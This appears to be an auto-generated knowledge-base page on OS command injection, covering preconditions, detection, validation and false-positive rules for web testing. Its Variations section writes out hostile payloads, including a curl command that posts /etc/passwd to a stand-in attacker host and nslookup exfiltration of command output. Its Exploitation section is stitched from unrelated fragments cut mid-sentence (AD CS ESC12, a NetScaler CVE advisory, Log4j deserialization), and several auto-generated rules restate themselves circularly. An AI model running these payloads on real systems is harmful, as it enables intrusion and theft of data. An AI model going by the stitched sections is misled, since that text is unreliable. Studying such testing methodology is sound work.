<!-- GENERATED from db/wks.db — do not edit -->
# OS Command Injection

## Definition

Attacker input reaches a shell or process launcher and becomes part of the executed command.

- **CWE:** 78
- **OWASP:** A03:2021
- **Surface:** web
- **Aliases:** ["command injection", "rce via command", "os command injection"]

Canonical home for `cmd`. Rendered from `db/wks.db` by `tools/taxonomy/build_taxonomy.py` — edit the rows, not this file.

## Root Cause

Not yet researched.

## Preconditions

**OS command injection is only reachable when the attacker-controlled string is concatenated into a value handed to a shell interpreter, not merely passed as a discrete element of an argument vector to a process-spawn API.**

Baseline: POST to a diagnostic endpoint with host=<valid-hostname> and observe the app invoke a helper process. Variant: the same field carrying the valid hostname followed by a shell metacharacter. The falsifiable test is not whether the response changes but whether a shell metacharacter is interpreted AT ALL. Black Hills describes exactly this boundary: their target was Apache on Red Hat and the semicolon at the start of the value separated the injected command from the original one the application expected, which means the app was building a shell command line rather than an argv array. Mandiant's source-code-review pipeline reaches the same conclusion structurally - it traces user input forward and asks whether the value ever reaches a dangerous sink, a function where malicious input could execute and cause harm, and it names command injection as a class only surfaced by that trace. So the prerequisite is a source-level determination: the sink must be a shell-invoking call, not an execve-style spawn. A parameterised subprocess call with a fixed argv and no shell is NOT this class regardless of what bytes it contains.

*Disproof:* Show a working end-to-end exploit where the value is passed as a discrete element of an argument vector to a process-spawn API that never invokes a shell interpreter (execve/posix_spawn, or StartProcess with an explicit argv and no cmd.exe). If the metacharacters still execute, the prerequisite as stated is false.

**A command-injection finding cannot be dismissed because a sanitizer appears on the tainted variable's path, since sanitizers, permissions, and routing conditions in enterprise applications are typically distributed across modules rather than co-located with the sink.**

The naive triage error: grep the code, find an escaping or validation call upstream of the sink, close the ticket. The falsifiable test is to trace the value across every hop, because the sanitizing call may guard one branch while a second path (a different HTTP verb, a JSON field instead of a form field, a batch job, an admin route) reaches the same sink unfiltered. Mandiant's source-code-review harness makes this structural: analysing an entry point in isolation is rarely sufficient because critical components like sanitizers, permissions, and routing conditions are often highly distributed, and a dedicated enrichment agent is dispatched per entry point to follow that distribution before a conclusion is drawn. The real-world failure mode is recorded verbatim by Black Hills, whose tester was convinced he had command injection while nothing worked, because he was reasoning from a single request shape rather than the set of shapes the sink accepts. So the prerequisite is: demonstrate reachability of the sink from a request-controlled value and enumerate every distinct path that reaches it. Prove the class boundary is crossed by showing data flow into the sink, not by showing the absence of a sanitiser string nearby.

*Disproof:* Enumerate every code path from every request-controlled input to the process-spawn sink and show each terminates at an escaping call that provably neutralises shell metacharacters before the spawn, with no bypass via encoding, double-decoding, or an alternate branch. If that holds, the claim is false for that target.

## Attack Surface

Surface: **web**.

The entry points and enabling conditions for this surface are enumerated under **Preconditions**; the observable signals are under **Detection**.

## Detection

**When an injection point accepts a command separator and the second command runs, but appending trailing padding makes it stop working at a fixed byte count, the cause is upstream storage truncation rather than a filter on metacharacters.**

Differential test: send the identical working injected request repeatedly, appending one harmless padding character at a time. Black Hills ran exactly this bisection and found a hard 32-character ceiling on the command length, which they attributed to the value being written to a database first. The signal matters because it separates two opposite conclusions. If a ceiling exists but metacharacters beyond it are silently truncated mid-token, the app has no metacharacter filter at all and the finding is command injection with a length constraint. If instead the app rejected the request specifically on detecting a metacharacter at any position, that would be a filter. The differential is whether the ceiling moves when you pad with a benign character and whether the truncation position is stable and predictable: a stable ceiling that truncates rather than rejects is a storage-width artefact. Measure each field separately, since ceilings are usually per-column. This signal also explains why negative results in this class are frequently misreported as not vulnerable rather than as not yet characterised.

*Disproof:* Show that the ceiling position shifts with the position of the metacharacter, or that requests above the ceiling are rejected with a validation error rather than silently accepted-and-truncated. That would indicate input filtering, not storage-width truncation.

**A convincing observation for this class is: Note the alternative validation channel if egress is blocked: command output shaped as a valid header line appears in the response headers rather than the body, which Black Hills exploited when only /etc/passwd returned.**

Derived from cmd.validation.outbound-callback-with-baseline-control-confirms-execution, which states the boundary for this class. The observation above is what a report must contain to be believed: an artifact the reviewer can re-check, not a claim the hunter asserts. A finding without it is an assertion.

*Disproof:* Not evidence when the observable cannot be produced at all -- blind, server-side-only, or identical-in-every-case behaviour leaves nothing to show. The originating rule (cmd.validation.outbound-callback-with-baseline-control-confirms-execution) states the full boundary.

**A convincing observation for this class is: The variant is the same hostname followed by a shell command separator and a trivially observable side effect: an outbound request from the server to an address you control.**

Derived from cmd.tech.command-separator-appended-after-valid-argument, which states the boundary for this class. The observation above is what a report must contain to be believed: an artifact the reviewer can re-check, not a claim the hunter asserts. A finding without it is an assertion.

*Disproof:* Not evidence when the observable cannot be produced at all -- blind, server-side-only, or identical-in-every-case behaviour leaves nothing to show. The originating rule (cmd.tech.command-separator-appended-after-valid-argument) states the full boundary.

**A convincing observation for this class is: Adjacent behaviour that produces the same observable result: When an injection point accepts a command separator and the second command runs, but appending trailing padding makes it stop working at a fixed byte count, the cause is upstream storage truncation rather than a filter on metacharacters.**

Derived from cmd.fp_rule.auto.derived, which states the boundary for this class. The observation above is what a report must contain to be believed: an artifact the reviewer can re-check, not a claim the hunter asserts. A finding without it is an assertion.

*Disproof:* Not evidence when the observable cannot be produced at all -- blind, server-side-only, or identical-in-every-case behaviour leaves nothing to show. The originating rule (cmd.fp_rule.auto.derived) states the full boundary.

## Exploitation

**If an attacker gains remote command execution on the host operating system, they can exploit the YubiHSM CA’s private key to create and issue certificates.**

within the domain and poses a risk of a full Domain compromise. 
 As seen in ESC8, an attacker can potentially gain full control of a domain by requesting a certificate for the Domain Controller's machine account. 
 ESC12 – ADCS CA on YubiHSM 
 In this scenario, administrators can store an AD CS Certificate Authority on a Yubico YubiHSM, a hardware security module used for enhanced protection. 
 If an attacker gains remote command execution on the host operating system, they can exploit the YubiHSM CA’s private key to create and issue certificates. This attack is possible because the plaintext password required to unlock the YubiHSM is stored in the registry key of the local machine: HKEY_LOCAL_MACHINE\SOFTWARE\Yubico\YubiHSM\AuthKeysetPassword. 
 ESC13 - OID Group Link Abuse 
 An Object Identifier (OID) is a unique identifier that distinguishes all Active Directory objects. The ms-DS-OIDToGroup-Link attribute links an issuance policy to a

*Disproof:* Refuted when remote command execution on the host does not expose the YubiHSM private key or the Keyset password, or when issued certificates cannot be created despite RCE. Settle it by checking whether the registry AuthKeysetPassword is readable and whether the key material can be used to issue certificates from the compromised host; if the key is not accessible or issuance is denied, the claim fails.

**Exploitation of CVE-2026-88772 bypasses authentication and triggers an unhandled termination of the NetScaler Packet Processing Engine (NSPPE) to establish initial root-level access.**

d evidence that organizations in North America and Europe in the government, financial services, technology, education, and legal and professional services sectors were likely impacted by this exploitation campaign, which has been ongoing since at least early September. According to vendor disclosures, threat actors are also actively exploiting a second zero-day vulnerability (CVE-2026-88771).  
 Exploitation of CVE-2026-88772 bypasses authentication and triggers an unhandled termination of the NetScaler Packet Processing Engine (NSPPE) to establish initial root-level access. Analysis of the actor’s post-exploitation toolkit reveals newly discovered custom PHP web shells, such as WHIPSHOT, capable of disguising Base64-encoded command-and-control (C&C) payloads within native HTTP headers. The toolkit also includes a novel companion Python tunneler, SLAPSHOT, capable of proxying traffic into internal networks for reconnaissance and credential theft. In at least one obse

*Disproof:* This is refuted if an authoritative source shows the described behaviour does not occur, does not grant access, or is already prevented by default framework configuration: "Exploitation of CVE-2026-88772 bypasses authentication and triggers an unhandled terminati".

**Relying exclusively on local NetScaler ACLs allows traffic to reach the vulnerable packet-processing engine (nsppe) before it is dropped.**

S on internet-facing NetScaler Gateway virtual servers where it is not required. In this campaign, the exploit payload is delivered over UDP/443 using Datagram Transport Layer Security (DTLS). 
 
 
 Restrict inbound UDP/443 upstream. Block inbound UDP/443 to affected appliances unless DTLS is explicitly required. This control should be implemented on an upstream perimeter firewall or edge router. Relying exclusively on local NetScaler ACLs allows traffic to reach the vulnerable packet-processing engine (nsppe) before it is dropped. 
 
 
 Implement upstream IP allow-listing where feasible. Organizations using NetScaler strictly for load balancing, or operating Access Gateways that serve a predictable set of external source IP addresses, should consider upstream network ACLs that drop unauthorized traffic before it reaches the appliance. 
 
 
 For public-facing VPNs supporting large remote workforces, this approach may not be

*Disproof:* This is refuted if an authoritative source shows the described behaviour does not occur, does not grant access, or is already prevented by default framework configuration: "Relying exclusively on local NetScaler ACLs allows traffic to reach the vulnerable packet-".

**A matching DTLS handshake failure followed within minutes by an NSPPE termination/crash on the same appliance is a strong exploitation signal and should be investigated with high priority.**

is 
 
 
 Alert on exploit-pattern DTLS failures. Look for SSL_HANDSHAKE_FAILURE events where ClientVersion is DTLSv1.0 and the reason is Handshake failure-Internal Error. Successful exploitation observed during this activity produced this event. Review individual occurrences and prioritize clusters originating from the same appliance. 
 
 
 Correlate DTLS failures with engine termination/crashes. A matching DTLS handshake failure followed within minutes by an NSPPE termination/crash on the same appliance is a strong exploitation signal and should be investigated with high priority. 
 
 
 Review unexpected inbound UDP/443. Focus on appliances where DTLS is disabled or not expected. Baseline the sources that normally establish DTLS connections with each Gateway. Because exploitation can require very little traffic, volume-based anomaly detection alone may not identify the activity. 
 
 
 Appliance Process and Memory Stability 
 
 
 Monitor for NSPPE termination/crashes. Gener

*Disproof:* This is refuted if an authoritative source shows the described behaviour does not occur, does not grant access, or is already prevented by default framework configuration: "A matching DTLS handshake failure followed within minutes by an NSPPE termination/crash on".

**Because exploitation can require very little traffic, volume-based anomaly detection alone may not identify the activity.**

engine termination/crashes. A matching DTLS handshake failure followed within minutes by an NSPPE termination/crash on the same appliance is a strong exploitation signal and should be investigated with high priority. 
 
 
 Review unexpected inbound UDP/443. Focus on appliances where DTLS is disabled or not expected. Baseline the sources that normally establish DTLS connections with each Gateway. Because exploitation can require very little traffic, volume-based anomaly detection alone may not identify the activity. 
 
 
 Appliance Process and Memory Stability 
 
 
 Monitor for NSPPE termination/crashes. Generate high-severity alerts for kernel messages indicating that an NSPPE process exited or was terminated by a signal. Also monitor for the creation of new NSPPE core files under /var/core/. 
 
 
 Alert when pitboss does not restart NSPPE. Monitor for pitboss messages containing pitboss NOT restarting NSPP

*Disproof:* This is refuted if an authoritative source shows the described behaviour does not occur, does not grant access, or is already prevented by default framework configuration: "Because exploitation can require very little traffic, volume-based anomaly detection alone".

**A separator character appended after an otherwise valid argument to a host or exec-style parameter causes the shell to run a second command, and its presence is provable by an outbound callback rather than by response reflection.**

Request shape: a diagnostic endpoint that shells out to a network utility, with the host field set to a valid hostname. The benign baseline produces normal output. The variant is the same hostname followed by a shell command separator and a trivially observable side effect: an outbound request from the server to an address you control. The differential lands on YOUR listener, not in the HTTP response. Black Hills injected a ping and confirmed receipt with a packet capture on their external host, which is a cleaner proof than any response artefact. That asymmetry matters for evasion: a command whose output is never returned still executes, so absence of output is not evidence of absence of execution. Keep the observable side effect non-destructive (a single outbound connection) so the test is reversible and leaves no artefact on the target. Placement note: a leading separator suffices when the app's own command text precedes your value, while a trailing separator is required when your value precedes a trailing argument the app appends.

*Disproof:* Show that the outbound connection you observed is emitted by the application's own pre-existing behaviour on that endpoint (for example it always contacts a monitoring or asset-lookup service) rather than by the injected command, by repeating the benign baseline and observing the same callback.

**An injection surface living in an HTTP request HEADER rather than a body parameter is missed by body-focused scanners entirely, so a body-only pass reports clean on a host that is executing attacker-supplied commands.**

Request shape: a normal-looking request carrying an ordinary vendor or protocol-specific header whose value is an encoded command, executed by a handler component on the server. Mandiant documented this exact pattern on exploited NetScaler gateways: one variant read Base64-encoded commands out of the HTTP_NSC_LDAP header and executed them via shell_exec() while returning Base64-encoded output, and a sibling variant did the same with the HTTP_NSC_CLIENTTYPE header. The parameter-borne variant of the same class is the semicolon-separated command Black Hills found appended after a valid hostname, so both halves of this item are attested: the class is not header-specific, but the header surface is the one automated coverage misses. Detection framing from the advisory is behavioural rather than signature-on-URI: watch for the execution sinks and for process spawns correlated with unusual header values on authenticated business endpoints. The hunting rule that follows is concrete - when a body-parameter pass comes back clean on an appliance or gateway, enumerate the request headers the application already reads and test each for the same sink.

*Disproof:* Show that the server ignores the tested header entirely for command execution - the same header value produces no child process and no outbound callback, and the application's own handling is a plain string compare. Then header-borne injection is not reachable on that target and the coverage gap does not apply.

**Where a fixed program (e.g. `ls`, `nslookup`, a converter) is invoked with an argument vector and no shell, an attacker who controls an argument starting with `-` can inject options/flags (e.g. `-aR` turning `ls -l <input>` into a recursive listing) — a CWE-88 weakness distinct from shell-metacharacter CWE-78.**

2026 web-improve research (A2A/OpenCode cross-checked). Title: 6.1 Argument injection (CWE-88) needs no shell and is not CWE-78

*Disproof:* ** If a leading-dash payload is treated as a literal filename/operand (no option effect, no extra output) and `--` end-of-options handling or allowlisted operand validation is present, argument injection does not exist on that call site.

**The same phantom `$Version` cookie quoted-string encoding that hides SQL separators (see 1.2) also hides command separators (`;`, `,`, `\n`, `\`) from WAF inspection, so a command-injection payload delivered inside a quoted cookie value can execute on the backend while the WAF sees an opaque string.**

2026 web-improve research (A2A/OpenCode cross-checked). Title: 6.2 Quoted-string cookie encoding delivers command-injection separators past WAFs (2025)

*Disproof:* ** If the quoted-cookie command payload and its unquoted twin are both blocked by the WAF, or both fail to produce a unique echo marker / OOB callback, the cookie parser discrepancy is not exploitable for command injection on that stack.

**Embedded/CGI web handlers that forward a JSON `form` parameter unsafely into a `popen()`/OS-command context allow command execution by a network-adjacent attacker (Viessmann Vitogate 300 CVE-2025-19494, disclosed Sep 2025), showing the sink is a framework `popen` call rather than an explicit shell string in application code.**

2026 web-improve research (A2A/OpenCode cross-checked). Title: 6.3 CGI `form` parameter forwarded to `popen()` — command injection in embedded web handlers (2025)

*Disproof:* ** If the crafted `form` parameter produces no echo marker, delay, or OOB callback while a benign form value works normally, the parameter is not forwarded to a command context on that firmware version.

**Quoted-string encoding in modern cookie parsers (PortSwigger Research 2025, "phantom $Version cookie") lets an attacker embed separators such as `;`, `,`, `\n`, `\` inside a quoted cookie value so a WAF misses SQLi/command-injection payloads that the backend parser still interprets.**

2026 web-improve research (A2A/OpenCode cross-checked). Title: 1.2 Phantom `$Version` cookie quoted-string encoding hides SQL/command separators from WAFs

*Disproof:* ** If the quoted-cookie payload and its unquoted twin produce identical WAF verdicts and identical backend responses, or the backend treats the quoted value as an opaque string with no separator interpretation, the quoted-string discrepancy is not exploitable on that stack.

**Both coincide at 2.8.2 (FOIS in log4j-core) and at 2.11.0 through 2.26.1 (FOIS in log4j-api); we confirmed command execution on 2.8.2 and on 2.11.0–2.26.1. Versions 2.9.1 and 2.10.0 carry the field, but no FOIS, so the specific allowlist bypass does not apply there.**

ctInputStream` in `log4j-api` |\n| :---- | :---- | :---- |\n| `2.6.2`, `2.7` | absent | absent |\n| `2.8` | present | absent |\n| `2.8.2` | present | present (log4j-core) |\n| `2.9.1,` `2.10.0` | present | absent |\n| `2.11.0` through `2.26.1` | present | present (log4j-api) |\n\nThe bypass requires both the `marshalledMessage` field and a `FilteredObjectInputStream` to be the bypassed component. Both coincide at 2.8.2 (FOIS in log4j-core) and at 2.11.0 through 2.26.1 (FOIS in log4j-api); we confirmed command execution on 2.8.2 and on 2.11.0–2.26.1. Versions 2.9.1 and 2.10.0 carry the field, but no FOIS, so the specific allowlist bypass does not apply there. We did not test every 2.x release, nor did we test Log4j 3 (discussion [#4168](https://archive.ph/Xowgn) says serialization is dropped there).\n\nThe defensive takeaway is the classpath: if the JVM that deserializes `LogEvent`s also ships a known gadget library, command execution is in play. If it does not, the inner `get()` can still run unfiltered code in whatever *is* on that JVM.\n\n## Settin

*Disproof:* Refuted when command execution is not confirmed on 2.8.2 or 2.11.0-2.26.1, or when 2.9.1 and 2.10.0 do execute via this bypass despite lacking FOIS. Settle it by running the allowlist bypass PoC on each version in a lab JVM and observing command execution; if the version matrix does not match the claimed coincidence, the version statement is false.

## Variations

**The concrete control that defeats command injection is the absence of a shell at the exec boundary, and the bypass is any code path that turns a safe argv-style call into a shell-invoking one, whether by enabling the shell option, using a legacy shell-invoking helper, or launching a Windows batch file.**

Mechanism: The concrete control that defeats command injection is the absence of a shell at the exec boundary, and the bypass is any code path that turns a safe argv-style call into a shell-invoking one, whether by enabling the shell option, using a legacy shell-invoking helper, or launching a Windows batch file. How to apply it in the field: treat this as the bypass it is — a hunter must be able to state the concrete observation that demonstrates it, with a request and response in hand, before the finding is reportable. Boundary of the rule: It is not a bypass if every reachable path uses the non-shell form and the platform is one where batch-file launching does not implicitly engage a shell; it is a bypass when a single reachable configuration change or a file-type dispatch routes the same user input through a shell, since then the argv boundary that made the call safe no longer exists.

*Disproof:* It is not a bypass if every reachable path uses the non-shell form and the platform is one where batch-file launching does not implicitly engage a shell; it is a bypass when a single reachable configuration change or a file-type dispatch routes the same user input through a shell, since then the argv boundary that made the call safe no longer exists.

**Blind command injection occurs when the application does not return injected command output in the HTTP response; it is confirmed and exploited with time delays, output redirection to a readable file, and out-of-band (OAST) channels.**

In blind OS command injection the application's response does not include command stdout. Detection uses time delays: injecting a command that pauses the shell (e.g. ; sleep 10 on Linux or & timeout 10 on Windows) and measuring the extra response time. Output can be redirected into a file inside the web root and retrieved over HTTP (e.g. & whoami > /var/www/static/whoami.txt &). OAST techniques force the server to make outbound network interactions: nslookup attacker-domain, curl, or ping, with the output exfiltrated in DNS sublabels or HTTP request bodies (e.g. nslookup `whoami`.attacker-domain, curl http://attacker/ -X POST -d "$(cat /etc/passwd)").

*Disproof:* The absence of command output in the response does not mean the injection is unexploitable: the command can be executed and its effect observed through side channels (delayed response, a file later fetched, or an outbound DNS/HTTP pingback), so blind findings are still high-value.

**An OS command injection variant also known as shell injection executes a command supplied by the attacker, because the input is passed to a command shell.**

Test procedure: record the output for a benign command as the baseline, then submit a command separator with a second command and compare the output against the baseline and against a literal string as the control.  Record the request, the response status, the relevant header or parameter values, and the baseline response for a legitimate caller before and after the probe so the differential is visible. Compare the probe response against the baseline and verify whether the protected behaviour occurred. Output from the injected second command that exceeds the baseline proves shell execution.

*Disproof:* Refuted when the separator command does not execute and the output matches the literal control, so injection did not occur. The distinguishing check is the injected output versus the baseline.

**On Unix systems a command injection variant uses backtick or dollar-parenthesis inline execution inside the original command, so the injected command runs as part of the argument rather than as a chained command.**

Inline execution is a distinct sub-form because it does not need a command separator and survives where separators are filtered. Test procedure: send a baseline request and record the response, then embed the echo marker inside backticks and inside dollar-parentheses in the same parameter in two separate probe requests. Compare each probe response for the marker and note which syntax executed, keeping the rest of the request identical. Record the request, the response status, the relevant header or parameter values, and the baseline response for a legitimate caller before and after the probe so the differential is visible. Compare the probe response against the baseline and verify whether the protected behaviour occurred.

*Disproof:* Refuted when neither the backtick form nor the dollar-parenthesis form produces the echo marker in the response, so inline execution syntax is not interpreted by the shell The distinguishing check is the echo marker in the response to the backtick probe and to the dollar-parenthesis probe versus the baseline response If that check shows the protected behaviour did not occur for the probe request, the claim does not hold for this endpoint.

**An out-of-band OS command injection variant encodes command output into a DNS lookup to an attacker-controlled domain, confirming execution even when the HTTP response never shows command output.**

Out-of-band confirmation works where both in-band output and response timing are unavailable, at the cost of requiring DNS egress. Test procedure: send a baseline request, then send the same request with an injected nslookup to a unique subdomain under a domain the tester controls, and watch for the DNS query arriving. Repeat with the command output embedded in the lookup name and compare which queries are observed. Record the request, the response status, the relevant header or parameter values, and the baseline response for a legitimate caller before and after the probe so the differential is visible. Compare the probe response against the baseline and verify whether the protected behaviour occurred.

*Disproof:* Refuted when no DNS query for the unique subdomain is observed after the probe request, so the injected nslookup command did not execute on the server The distinguishing check is the presence or absence of the unique attacker-domain DNS query after the probe request measured against the baseline window If that check shows the protected behaviour did not occur for the probe request, the claim does not hold for this endpoint.

## Technology / Framework Considerations

Not yet researched.

## API Considerations

Not yet researched.

## Attack Chains

- `chain.cmd.auto.01` — cmd: observe, exercise, confirm (goal: `Establish, exercise and confirm a cmd condition on an authorised target without relying on anyone else's data.`)

## Real-World Examples

Not yet researched.

## Common False Positives

**A command-injection endpoint whose payload stops working past a fixed character count is NOT evidence of a working metacharacter filter; it is an unresolved length constraint and the injection remains fully exploitable.**

This rule prevents an UNDER-report, which is the more expensive error than a false positive. The tell is a hard byte ceiling at which the payload silently stops having effect, with no validation error and no shift in position relative to the metacharacter. Black Hills initially concluded they were stuck, then bisected with padding and found a 32-character ceiling they attributed to a database write - the injection had been real the whole time. A reviewer who sees that a 60-character payload did not work and records filtered has made exactly that mistake. The rule: truncation is not filtering. Falsification is cheap and must be done - pad the payload with a benign character to isolate the ceiling, then re-test with a SHORT payload that fits underneath it. If the short payload executes, there is no filter and the ceiling is merely a constraint to design around. Mandiant's post is the right posture to cite when escalating this, because human-in-the-loop validation of confirmed findings effectively minimizes false positives while the harder problem the harness still has to solve is false negatives: a quiet ceiling is exactly where those hide.

*Disproof:* Show that the server rejects rather than silently truncates any request exceeding the ceiling, or that a short payload placed after the ceiling boundary still fails. Then the length limit is an enforced control rather than a truncation artefact.

**A 4xx response to an injected payload is not a defence, because many shells still execute the injected portion and the process status is then swallowed by the application, so a non-2xx proves nothing about whether the injected command ran.**

Mechanism: A 4xx response to an injected payload is not a defence, because many shells still execute the injected portion and the process status is then swallowed by the application, so a non-2xx proves nothing about whether the injected command ran. How to apply it in the field: treat this as the fp_rule it is — a hunter must be able to state the concrete observation that demonstrates it, with a request and response in hand, before the finding is reportable. Boundary of the rule: It is a genuine defence only when the payload never reached a shell, shown by an out-of-band absence of any effect including no DNS or callback attempt; a clean error page with no side-channel observation is inconclusive rather than exculpatory, and should be recorded as an untested negative.

*Disproof:* It is a genuine defence only when the payload never reached a shell, shown by an out-of-band absence of any effect including no DNS or callback attempt; a clean error page with no side-channel observation is inconclusive rather than exculpatory, and should be recorded as an untested negative.

**Concatenating user input into an argument vector without invoking a shell is not command injection, because the process never parses the argument as shell syntax; the finding only becomes real at the point a shell interpreter is explicitly engaged.**

Mechanism: Concatenating user input into an argument vector without invoking a shell is not command injection, because the process never parses the argument as shell syntax; the finding only becomes real at the point a shell interpreter is explicitly engaged. How to apply it in the field: treat this as the fp_rule it is — a hunter must be able to state the concrete observation that demonstrates it, with a request and response in hand, before the finding is reportable. Boundary of the rule: It IS injection when a shell is invoked explicitly with a single composed string, or when the runtime spawns a shell regardless of the call shape (batch files on Windows being the documented case); it is NOT injection when the value stays a discrete argv element in a call that does not implicitly choose a shell, because metacharacters in an unparsed argument have no meaning.

*Disproof:* It IS injection when a shell is invoked explicitly with a single composed string, or when the runtime spawns a shell regardless of the call shape (batch files on Windows being the documented case); it is NOT injection when the value stays a discrete argv element in a call that does not implicitly choose a shell, because metacharacters in an unparsed argument have no meaning.

**Reject a cmd finding until it is distinguished from the adjacent behaviour this class also covers. "A command-injection finding cannot be dismissed because a sanitizer appears on the tainted variable's path, since sanitizers, permissions, and routing conditions in enterprise applications are typically distributed across modules rather..." and "When an injection point accepts a command separator and the second command runs, but appending trailing padding makes it stop working at a fixed byte count, the cause is upstream storage truncation rather than a filter on metacharacters." share a surface and a symptom, so a response that matches the first is not evidence for it while the second remains possible.**

Hypothesis under test: A command-injection finding cannot be dismissed because a sanitizer appears on the tainted variable's path, since sanitizers, permissions, and routing conditions in enterprise applications are typically distributed across modules rather...

Adjacent behaviour that produces the same observable result: When an injection point accepts a command separator and the second command runs, but appending trailing padding makes it stop working at a fixed byte count, the cause is upstream storage truncation rather than a filter on metacharacters.

Why this is worth checking before reporting: both are recorded in this class as gated knowledge, so a tester who stops at the first match will report one of them. The two differ in what the server actually did with the input, and that difference is observable in the response rather than in the request.

Required before treating this as a finding: capture the response that demonstrates the first behaviour specifically, and confirm the second is not what was observed.

*Disproof:* This rule is wrong if a controlled test shows the two behaviours can never co-occur on the same surface, or if the corpus entry for "When an injection point accepts a command separator and the second com" is out of date. In that case this class needs its false-positive guidance rewritten rather than deleted.

**Applying a whole-command metacharacter escaper and calling the argument safe is the classic false negative, because that function is meant for sanitising a command string rather than for quoting a single argument, and the two goals fail in opposite directions.**

Mechanism: Applying a whole-command metacharacter escaper and calling the argument safe is the classic false negative, because that function is meant for sanitising a command string rather than for quoting a single argument, and the two goals fail in opposite directions. How to apply it in the field: treat this as the fp_rule it is — a hunter must be able to state the concrete observation that demonstrates it, with a request and response in hand, before the finding is reportable. Boundary of the rule: It IS adequate when every attacker-controlled value is passed as a quoted single argument to a function that treats the quote as a boundary; it is NOT adequate when the value is concatenated into a command string and escaped with the command-level routine, because escaping designed for one position does not establish quoting at an argument boundary and can leave separators live.

*Disproof:* It IS adequate when every attacker-controlled value is passed as a quoted single argument to a function that treats the quote as a boundary; it is NOT adequate when the value is concatenated into a command string and escaped with the command-level routine, because escaping designed for one position does not establish quoting at an argument boundary and can leave separators live.
**Hypothesis:** A parameter value containing a semicolon means the shell will execute the trailing text
- Invalidated by: the marker never appeared and the trailing text was treated as part of the product ID, so the parameter is quoted for the shell
- **Rejection rule:** a semicolon in a parameter is not a finding until an injected echo marker appears in the response

**Hypothesis:** A slow response to a file request means an injected sleep command executed
- Invalidated by: the sleep probe and baseline times overlapped, so the delay came from the backend and not from command execution
- **Rejection rule:** a slow endpoint is not a finding until a sleep probe is slower than both the baseline and a zero-count control

**Hypothesis:** A 4xx response to an injected payload is not a defence, because many shells still execute the injected portion and the process status is then swallowed by the application, so a non-2xx proves nothing about whether the injected command ran.
- Invalidated by: It is a genuine defence only when the payload never reached a shell, shown by an out-of-band absence of any effect including no DNS or callback attempt; a clean error page with no side-channel observation is inconclusive rather than exculpatory, and should be recorded as an untested negative.
- **Rejection rule:** A 4xx response to an injected payload is not a defence, because many shells still execute the injected portion and the process status is then swallowed by the application, so a non-2xx proves nothing about whether the injected command ran.

**Hypothesis:** Concatenating user input into an argument vector without invoking a shell is not command injection, because the process never parses the argument as shell syntax; the finding only becomes real at the point a shell interpreter is explicitly engaged.
- Invalidated by: It IS injection when a shell is invoked explicitly with a single composed string, or when the runtime spawns a shell regardless of the call shape (batch files on Windows being the documented case); it is NOT injection when the value stays a discrete argv element in a call that does not implicitly choose a shell, because metacharacters in an unparsed argument have no meaning.
- **Rejection rule:** Concatenating user input into an argument vector without invoking a shell is not command injection, because the process never parses the argument as shell syntax; the finding only becomes real at the point a shell interpreter is explicitly engaged.

**Hypothesis:** Applying a whole-command metacharacter escaper and calling the argument safe is the classic false negative, because that function is meant for sanitising a command string rather than for quoting a single argument, and the two goals fail in opposite directions.
- Invalidated by: It IS adequate when every attacker-controlled value is passed as a quoted single argument to a function that treats the quote as a boundary; it is NOT adequate when the value is concatenated into a command string and escaped with the command-level routine, because escaping designed for one position does not establish quoting at an argument boundary and can leave separators live.
- **Rejection rule:** Applying a whole-command metacharacter escaper and calling the argument safe is the classic false negative, because that function is meant for sanitising a command string rather than for quoting a single argument, and the two goals fail in opposite directions.

## Validation

**A command-injection report is confirmed when the baseline request produces no connection to a test listener and the variant produces exactly one unsolicited connection, and is falsified when the baseline produces the same connection.**

Validation protocol, in order. First establish the control: issue the benign request (valid hostname, no metacharacter) and confirm your listener receives nothing. Then issue the variant with the separator and a probe directed at your listener, and confirm exactly one connection arrives inside the request's latency window. Black Hills used precisely this control - a ping they captured with tcpdump on their own external server - and it is the step most often skipped, which is why testers concluded nothing worked while already holding confirmed injection. The falsification side is equally load-bearing: if the endpoint's normal behaviour already contacts that host (asset lookup, monitoring agent, webhook), the callback is noise and proves nothing. So the control is mandatory, and if you cannot run one, the honest report says unconfirmed rather than confirmed. Keep the probe to a single outbound connection and tear the listener down immediately - this is a reachability test, not a payload drop. Note the alternative validation channel if egress is blocked: command output shaped as a valid header line appears in the response headers rather than the body, which Black Hills exploited when only /etc/passwd returned.

*Disproof:* The benign baseline request produces the same inbound connection to your listener. Then the callback is application behaviour rather than proof of injected execution, and the finding is not validated.

**The convincing command-injection evidence is a request/response pair where an injected unique marker string comes back verbatim in the command output or in an out-of-band callback, which separates real execution from a blocked or merely reflected payload.**

Mechanism: The convincing command-injection evidence is a request/response pair where an injected unique marker string comes back verbatim in the command output or in an out-of-band callback, which separates real execution from a blocked or merely reflected payload. How to apply it in the field: treat this as the validation it is — a hunter must be able to state the concrete observation that demonstrates it, with a request and response in hand, before the finding is reportable. Boundary of the rule: If the marker never appears anywhere the attacker can observe, there is no proof of execution and the report must stay at attempted-injection; a delay or an error message that echoes the payload back does not demonstrate that a process ran, because the echo alone is explained by reflection into the response.

*Disproof:* If the marker never appears anywhere the attacker can observe, there is no proof of execution and the report must stay at attempted-injection; a delay or an error message that echoes the payload back does not demonstrate that a process ran, because the echo alone is explained by reflection into the response.

**A blind OS command injection is confirmed when an injected ping command measurably delays the HTTP response time compared with the baseline request to the same endpoint.**

Time delay is the blind confirmation channel when the application never returns command output in the response. Test procedure: measure the response time of several baseline requests to the endpoint, then send the same request with an injected ping to the loopback address with a fixed packet count and measure the response time again. Compare the median probe time against the median baseline time and repeat with a zero-count control. Record the request, the response status, the relevant header or parameter values, and the baseline response for a legitimate caller before and after the probe so the differential is visible. Compare the probe response against the baseline and verify whether the protected behaviour occurred.

*Disproof:* Refuted when the probe response time is indistinguishable from the baseline response time across repetitions, so the injected command did not execute The distinguishing check is the median response time of the ping probe versus the median baseline response time for the identical request If that check shows the protected behaviour did not occur for the probe request, the claim does not hold for this endpoint.

**To decide this case, observe: How to apply it in the field: treat this as the fp_rule it is — a hunter must be able to state the concrete observation that demonstrates it, with a request and response in hand, before the finding is reportable.**

Derived from cmd.fp_rule.a_404_on_the_injected_path_is_not_evidence_the_endpoint_is_safe, which states the false-positive boundary for this class. The observable above is what separates a real finding from the pattern that only looks like one. A hunter who cannot produce this observation in a request/response pair does not have a finding yet.

*Disproof:* This test does not apply where the surrounding behaviour is unobservable -- for example when the response is identical in every case, or when the only evidence is server-side and not reflected to the requester. The originating rule (cmd.fp_rule.a_404_on_the_injected_path_is_not_evidence_the_endpoint_is_safe) states the full boundary.

**To decide this case, observe: Keep the probe to a single outbound connection and tear the listener down immediately - this is a reachability test, not a payload drop.**

